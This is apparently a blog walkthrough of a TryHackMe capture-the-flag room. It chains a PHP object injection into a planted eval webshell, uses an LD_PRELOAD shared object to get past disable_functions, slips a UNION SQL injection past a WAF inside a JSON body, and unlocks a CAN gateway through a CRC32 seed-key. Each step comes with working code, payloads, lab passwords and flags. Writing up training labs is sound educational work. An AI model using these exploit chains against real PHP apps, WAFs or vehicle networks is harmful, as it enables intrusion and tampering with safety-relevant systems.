---
title: "TryHackMe SQ9 CAN-mas: Object Injection to the CAN Bus"
date: 2026-12-27T15:20:00+05:30
lastmod: 2026-12-27T15:20:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-sq9/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Side Quest
  - php object injection
  - waf bypass
  - sql injection
  - can bus
  - uds
  - automotive security

draft: false
description: "SQ9 Dashing Through the CAN-mas walkthrough: chain a PHP object injection to root, slip a SQL injection past a Flask WAF via JSON, then unlock a crc32 CAN gateway."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|

SQ9 is the Insane boot2root that closes out the Advent of Cyber 2026 side quests. It is three rooms stacked into one: a PHP dashboard you break with a signed-cookie object injection, a Flask fleet registry that trusts the wrong content type, and a simulated car network where a diagnostic gateway hands out its memory because its security routine is just a CRC32. Each layer gives you the key material for the next.

Three flags, three primitives:

- Flag 1: `pb_prefs` PHP object injection plus an `LD_PRELOAD` trick to beat `disable_functions`, landing root on box1.
- Flag 2: a content-type parser mismatch that walks a SQL injection straight past the registry WAF.
- Flag 3: UDS over a CAN-over-TCP bridge, where `SecurityAccess` uses `key = crc32(seed)` and `ReadMemoryByAddress` reads the flag out of the gateway.

## Layer one: PeakBoard and the signed cookie

PeakBoard is a PHP 8.2 dashboard on box1. It keeps user preferences in a `pb_prefs` cookie that is not just data: it is `base64( hmac_sha256_hex(KEY, body) + "." + zlib(body) )` wrapping a serialized PHP object. If you can sign a cookie, you control what PHP unserializes, and that is a textbook object injection.

The signing key is `APP_SECRET` (a static value, `pb_f83a1d2e9c7b4a5f6d8e1c3b7a9d2f4e`, leaked from a config backup) concatenated with a two-hex `RUNTIME_KEY` nonce that changes every lease. The build no longer sets a `pb_prefs` cookie on first visit, so there is nothing to capture and brute offline. The answer is to brute-forge: sign the gadget with all 256 possible nonces and send each one. Only the cookie whose nonce matches the server's `RUNTIME_KEY` passes signature verification and gets unserialized, so the right one fires and the other 255 are ignored.

The gadget is a `BatchProcessor` holding a `CacheWarmer` whose destructor writes a file:

```python
shell = b'<?php if(isset($_POST["c"])){ eval(base64_decode($_POST["c"])); } ?>'
cw = b'O:11:"CacheWarmer":2:{' + prot(b"storePath") + s(b"/var/www/html") \
   + prot(b"entryKey") + s(b"pbx.php") + b'}'
payload = b'O:14:"BatchProcessor":2:{' + prot(b"handler") + cw \
   + prot(b"pending") + s(shell) + b'}'

for i in range(256):
    body = zlib.compress(payload)
    key  = BASE + ("%02x" % i).encode()
    sig  = hmac.new(key, body, hashlib.sha256).hexdigest().encode()
    cookie = base64.b64encode(sig + b"." + body)
    requests.get(URL, headers={"Cookie": "pb_prefs=" + quote(cookie)})
```

That drops `pbx.php`, a webshell. The catch: `disable_functions` is set, and `open_basedir` fences PHP file operations. An exec'd process is not bound by `open_basedir`, though, so the working primitive is to preload a small shared object and trigger it through `mail()` (sendmail is present):

```c
// evil.so constructor
__attribute__((constructor)) void run() {
    unsetenv("LD_PRELOAD");          // stop the fork bomb
    system(getenv("PBCMD"));
}
```

```php
putenv("PBCMD=id > /tmp/x 2>&1; chmod 666 /tmp/x");
putenv("LD_PRELOAD=/tmp/gc/evil.so");
@mail("a@localhost","s","b");
putenv("LD_PRELOAD=");
```

Command execution as `www-data`. From `/entrypoint.sh` the root password falls out (`Nx_W@F_Acc3ss!_8832`, also the registry's `svc_waf` account). `su` needs a pty, so drive it with a `pty.fork` helper, then read `/flag.txt`:

```
THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}
```

The name is the lesson: chained primitives beat point exploits.

## Layer two: the registry that trusts the content type

The Creek Fleet Registry is a Flask app on box1's neighbour, reachable from box1 at `10.10.10.2`. Log in with `svc_waf:Nx_W@F_Acc3ss!_8832` and you get a dashboard that searches devices and services.

A WAF sits in front of every request as a `before_request` hook. It inspects the query string on every request, and it inspects form, text, and XML bodies for SQL keywords (`OR`, `AND`, `UNION`, `-- `, `||`, `LIKE`). Any injection in the URL or a form body gets a flat `WAF_DENY`. What it does not inspect is an `application/json` body.

The mismatch is that the endpoints read their search parameter from `request.values`, which includes the JSON body, while the WAF decided a JSON request was not a form submission and skipped it. So the same `service` parameter that is locked down in the query string is wide open in a JSON body:

```bash
curl -s -b cookies -H 'Content-Type: application/json' \
  -X POST --data '{"service":"x'"'"' UNION SELECT 1,2,3,4,5,6-- -"}' \
  http://10.10.10.2:8080/api/diagnostics
```

Six columns, with position two rendering as a readable string. From there it is ordinary SQLite enumeration. The `ops.db` tables are `internal_services`, `waf_bypass_flags`, and `network_zones`:

```bash
"x' UNION SELECT 1,(SELECT group_concat(name) FROM sqlite_master WHERE type='table'),3,4,5,6-- -"   // tables
"x' UNION SELECT 1,group_concat(flag),3,4,5,6 FROM waf_bypass_flags-- -"   // the flag
```

```
THM{c0nt3nt_typ3_waf_byp4ss3d}
```

The flag theme says it plainly: a filter that keys off what a request claims to be, not what the framework actually parses, is a filter you route around by relabelling the request.

## Layer three: the CAN bus and a CRC32 that guards nothing

The `network_zones` table points at a management segment, `10.10.20.0/24`, and the service list names a CAN-over-TCP bridge at `10.10.20.3:29536`. Box1 only routes its own subnet, so as root you add the route through the registry, which bridges the two zones:

```bash
ip route add 10.10.20.0/24 via 10.10.10.2
```

Now the CAN bus is reachable. Frames are twelve bytes on the wire: a four-byte arbitration ID (big-endian) followed by eight data bytes, with ISO-TP handling anything longer than one frame. The bus is noisy with background traffic, so the trick is to send to a diagnostic ID and only read replies on the response ID, which is the request ID plus eight.

Probing `0x7E0` through `0x7E7` with a `SecurityAccess` seed request shows the gateway at `0x7E7`. Several other ECUs answer too, but they reject the key: those are decoys running a real signature scheme. The gateway's seed-to-key is a plain CRC32, no secret at all. You have to enter the extended session first, or the seed request is refused:

```python
send([0x02, 0x10, 0x03])                      # DiagnosticSessionControl
seed = request([0x02, 0x27, 0x01])            # request seed, level 1
key  = struct.pack(">I", zlib.crc32(seed))    # crc32, big-endian
send([0x06, 0x27, 0x02] + key)                # -> 67 02, unlocked
```

`ReadMemoryByAddress` needs a second level, so repeat the dance with sub-functions `0x03` and `0x04`. With both levels granted, service `0x23` reads memory. The address-and-length format `0x14` means one size byte and four address bytes. Walk the low region in small chunks, keep the session alive with `TesterPresent`, and the flag is sitting in plaintext at `0x2000`:

```python
send([0x06, 0x23, 0x14] + struct.pack(">I", 0x2000) + bytes([0x40]))   // read 0x40 bytes at 0x2000
```

```
THM{d14g_m0dul3_pwn3d_g4t3w4y}
```

A gateway that gates real diagnostic functions behind a challenge anyone can recompute is not gated at all.

## What the room teaches

Every layer is the same mistake in a different costume. A signed cookie is only as good as the secret behind it, and a static base secret with a two-hex nonce is brute-forceable in 256 tries. A WAF that classifies by content type instead of parsing like the app does is a sign on a door the app left unlocked. And an automotive security routine whose key is a public function of the seed is theatre. The chain works because each component trusts the layer below it to have done the hard part, and none of them did.

Room solved 100%: 1 task, 3 answers.
